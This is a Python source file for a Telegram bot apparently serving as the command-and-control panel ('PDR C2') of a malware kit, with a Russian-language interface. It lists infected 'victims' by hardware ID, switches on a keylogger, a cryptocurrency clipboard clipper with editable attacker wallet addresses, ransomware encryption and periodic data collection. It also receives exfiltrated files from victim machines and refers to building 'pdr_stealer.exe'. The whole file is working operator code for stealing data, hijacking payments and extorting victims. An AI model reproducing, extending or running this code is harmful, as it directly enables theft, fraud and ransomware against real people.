import os
import io
import json
import time
import base64
import zipfile
import tempfile
import threading
from pathlib import Path

import telebot
from telebot import types
from Crypto.Cipher import AES
from Crypto.Protocol.KDF import PBKDF2

ROOT = Path(__file__).resolve().parent
CONFIG = json.loads((ROOT / "config.json").read_text(encoding="utf-8"))

BOT_TOKEN = CONFIG["bot_token"]
ADMIN_ID  = CONFIG["admin_id"]

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

# ---- in-memory state (persist to disk in real deployments) ----
STATE = {
    "clipper":       bool(CONFIG.get("clipper", {}).get("enabled")),
    "keylogger":     True,
    "ransom":        bool(CONFIG.get("ransom", {}).get("enabled")),
    "collection":    True,
    "interval_min":  CONFIG.get("collection_interval_min", 15),
    "addresses":     CONFIG.get("clipper", {}).get("addresses", {}),
    "victims":       {},   # hwid -> {...}
}

def _is_admin(msg) -> bool:
    return msg.from_user and msg.from_user.id == ADMIN_ID

# ---------- keyboards ----------
def main_menu() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("🟢 Статус", callback_data="status"),
        types.InlineKeyboardButton("👥 Жертвы", callback_data="victims"),
    )
    kb.add(
        types.InlineKeyboardButton(
            f"📦 Сбор: {'ON' if STATE['collection'] else 'OFF'}",
            callback_data="toggle_collection",
        ),
        types.InlineKeyboardButton(
            f"📝 Кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}",
            callback_data="toggle_keylogger",
        ),
    )
    kb.add(
        types.InlineKeyboardButton(
            f"💰 Клиппер: {'ON' if STATE['clipper'] else 'OFF'}",
            callback_data="toggle_clipper",
        ),
        types.InlineKeyboardButton(
            f"🔒 Шифр: {'ON' if STATE['ransom'] else 'OFF'}",
            callback_data="toggle_ransom",
        ),
    )
    kb.add(
        types.InlineKeyboardButton("⚙️ Интервал", callback_data="interval_menu"),
        types.InlineKeyboardButton("💳 Адреса", callback_data="addresses"),
    )
    kb.add(
        types.InlineKeyboardButton("🛠 Собрать exe", callback_data="build"),
        types.InlineKeyboardButton("📊 Логи", callback_data="logs"),
    )
    return kb

def interval_menu() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=4)
    for m in (1, 5, 15, 30, 60, 120, 240):
        kb.add(types.InlineKeyboardButton(f"{m} мин", callback_data=f"set_interval_{m}"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
    return kb

def addresses_menu() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    for chain in STATE["addresses"]:
        kb.add(types.InlineKeyboardButton(f"✏️ {chain}", callback_data=f"edit_addr_{chain}"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
    return kb

def back_menu() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup()
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
    return kb

# ---------- handlers ----------
@bot.message_handler(commands=["start"])
def cmd_start(msg):
    if not _is_admin(msg):
        bot.reply_to(msg, "⛔ доступ закрыт")
        return
    bot.send_message(msg.chat.id,
        f"<b>PDR C2</b>\n"
        f"admin: <code>{ADMIN_ID}</code>\n"
        f"жертв: <b>{len(STATE['victims'])}</b>\n\n"
        f"выбери действие:",
        reply_markup=main_menu())

@bot.callback_query_handler(func=lambda c: c.data == "menu")
def cb_menu(call):
    bot.edit_message_text("выбери действие:", call.message.chat.id,
        call.message.message_id, reply_markup=main_menu())

@bot.callback_query_handler(func=lambda c: c.data == "status")
def cb_status(call):
    txt = (
        f"<b>СТАТУС</b>\n"
        f"📦 сбор: {'ON' if STATE['collection'] else 'OFF'}\n"
        f"⏱ интервал: {STATE['interval_min']} мин\n"
        f"📝 кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}\n"
        f"💰 клиппер: {'ON' if STATE['clipper'] else 'OFF'}\n"
        f"🔒 шифр: {'ON' if STATE['ransom'] else 'OFF'}\n"
        f"👥 жертв: {len(STATE['victims'])}\n"
    )
    bot.edit_message_text(txt, call.message.chat.id, call.message.message_id,
        reply_markup=back_menu())

@bot.callback_query_handler(func=lambda c: c.data == "victims")
def cb_victims(call):
    if not STATE["victims"]:
        bot.edit_message_text("жертв пока нет.", call.message.chat.id,
            call.message.message_id, reply_markup=back_menu())
        return
    kb = types.InlineKeyboardMarkup(row_width=1)
    for hwid, info in STATE["victims"].items():
        label = f"{hwid[:16]}… | {info.get('username','?')} | {info.get('os','?')[:20]}"
        kb.add(types.InlineKeyboardButton(label, callback_data=f"victim_{hwid}"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
    bot.edit_message_text(f"<b>Жертвы ({len(STATE['victims'])})</b>",
        call.message.chat.id, call.message.message_id, reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("victim_"))
def cb_victim(call):
    hwid = call.data.split("_", 1)[1]
    info = STATE["victims"].get(hwid, {})
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("🔓 Расшифровать", callback_data=f"decrypt_{hwid}"),
        types.InlineKeyboardButton("🗑 Удалить", callback_data=f"drop_{hwid}"),
    )
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="victims"))
    bot.edit_message_text(
        f"<b>{hwid}</b>\n"
        f"user: {info.get('username','?')}\n"
        f"os: {info.get('os','?')}\n"
        f"last: {info.get('time','?')}\n",
        call.message.chat.id, call.message.message_id, reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_"))
def cb_toggle(call):
    key = call.data[len("toggle_"):]
    if key == "collection":
        STATE["collection"] = not STATE["collection"]
    elif key == "keylogger":
        STATE["keylogger"] = not STATE["keylogger"]
    elif key == "clipper":
        STATE["clipper"] = not STATE["clipper"]
    elif key == "ransom":
        STATE["ransom"] = not STATE["ransom"]
    bot.edit_message_text("обновлено.", call.message.chat.id,
        call.message.message_id, reply_markup=main_menu())

@bot.callback_query_handler(func=lambda c: c.data == "interval_menu")
def cb_interval_menu(call):
    bot.edit_message_text("выбери интервал:", call.message.chat.id,
        call.message.message_id, reply_markup=interval_menu())

@bot.callback_query_handler(func=lambda c: c.data.startswith("set_interval_"))
def cb_set_interval(call):
    m = int(call.data.split("_")[-1])
    STATE["interval_min"] = m
    bot.edit_message_text(f"интервал = {m} мин", call.message.chat.id,
        call.message.message_id, reply_markup=main_menu())

@bot.callback_query_handler(func=lambda c: c.data == "addresses")
def cb_addresses(call):
    lines = "\n".join(f"<code>{k}</code>: {v}" for k, v in STATE["addresses"].items())
    bot.edit_message_text(f"<b>Адреса клиппера</b>\n{lines}",
        call.message.chat.id, call.message.message_id, reply_markup=addresses_menu())

@bot.callback_query_handler(func=lambda c: c.data.startswith("edit_addr_"))
def cb_edit_addr(call):
    chain = call.data[len("edit_addr_"):]
    msg = bot.send_message(call.message.chat.id,
        f"отправь новый адрес для <b>{chain}</b>:\n"
        f"текущий: <code>{STATE['addresses'].get(chain,'')}</code>",
        reply_markup=types.ForceReply())
    bot.register_next_step_handler(msg, lambda m: _set_addr(m, chain))

def _set_addr(msg, chain):
    if not _is_admin(msg):
        return
    STATE["addresses"][chain] = msg.text.strip()
    bot.reply_to(msg, f"✅ {chain} = {STATE['addresses'][chain]}", reply_markup=main_menu())

@bot.callback_query_handler(func=lambda c: c.data.startswith("decrypt_"))
def cb_decrypt(call):
    hwid = call.data[len("decrypt_"):]
    bot.answer_callback_query(call.id, f"decrypt requested for {hwid}")
    bot.send_message(ADMIN_ID,
        f"⚠️ Расшифровка <code>{hwid}</code> — нужен локальный запуск на машине жертвы.\n"
        f"Ключ будет отправлен через C2 канал.",
        reply_markup=back_menu())

@bot.callback_query_handler(func=lambda c: c.data.startswith("drop_"))
def cb_drop(call):
    hwid = call.data[len("drop_"):]
    STATE["victims"].pop(hwid, None)
    bot.edit_message_text(f"удалён {hwid}", call.message.chat.id,
        call.message.message_id, reply_markup=main_menu())

@bot.callback_query_handler(func=lambda c: c.data == "build")
def cb_build(call):
    bot.answer_callback_query(call.id, "сборка = GitHub Actions (см. workflow)")
    bot.send_message(call.message.chat.id,
        "📦 Сборка через GitHub Actions.\n"
        "push → artifact <code>pdr_stealer.exe</code>",
        reply_markup=back_menu())

@bot.callback_query_handler(func=lambda c: c.data == "logs")
def cb_logs(call):
    bot.send_message(call.message.chat.id,
        f"recent victims: {list(STATE['victims'].keys())[-5:]}",
        reply_markup=back_menu())

# ---------- incoming reports from victim ----------
@bot.message_handler(content_types=["document"])
def on_document(msg):
    """victim-side exfil comes here with caption=hwid=..."""
    if msg.caption:
        import re
        m = re.search(r"hwid=([A-F0-9]+)", msg.caption)
        if m:
            hwid = m.group(1)
            STATE["victims"].setdefault(hwid, {
                "username": "?",
                "os": "?",
                "time": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
    # forward to admin chat
    try:
        bot.forward_message(ADMIN_ID, msg.chat.id, msg.message_id)
    except Exception:
        pass

@bot.message_handler(commands=["broadcast"])
def cmd_broadcast(msg):
    if not _is_admin(msg):
        return
    bot.send_message(msg.chat.id, "broadcast не реализован в этом билде.")

if __name__ == "__main__":
    print(f"[bot] starting, admin={ADMIN_ID}")
    bot.infinity_polling(timeout=30, long_polling_timeout=30)
